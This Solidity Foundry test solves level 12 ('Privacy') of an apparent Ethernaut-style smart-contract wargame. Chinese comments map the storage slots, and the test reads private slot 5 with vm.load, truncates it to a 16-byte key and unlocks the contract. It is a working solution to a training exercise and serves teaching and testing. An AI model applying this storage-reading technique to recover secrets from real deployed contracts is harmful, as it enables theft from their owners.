// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {PrivacyFactory} from "../src/levels/PrivacyFactory.sol";
import {Privacy} from "../src/levels/Privacy.sol";

// Level 12: Privacy
// 存储布局：slot 0=locked, 1=ID, 2=三个小变量打包, 3-5=data[0..2]
// 钥匙 = bytes16(data[2])（前 16 字节）；vm.load 直读 slot 5
contract Level12_Privacy_Test is Test {
    address public player = makeAddr("player");
    PrivacyFactory public factory;
    Privacy public instance;

    function setUp() public {
        factory = new PrivacyFactory();
        instance = Privacy(factory.createInstance(player));
        assertTrue(instance.locked(), "should start locked");
    }

    function test_Solve() public {
        // 读 slot 5：data[2] 完整 32 字节
        bytes32 data2 = vm.load(address(instance), bytes32(uint256(5)));

        // unlock 只比前 16 字节：bytes32 → bytes16 保留高位（截掉右半）
        bytes16 key = bytes16(data2);

        vm.prank(player);
        instance.unlock(key);

        assertFalse(instance.locked(), "still locked");
        assertTrue(
            factory.validateInstance(payable(address(instance)), player),
            "level 12 not cleared"
        );
    }
}
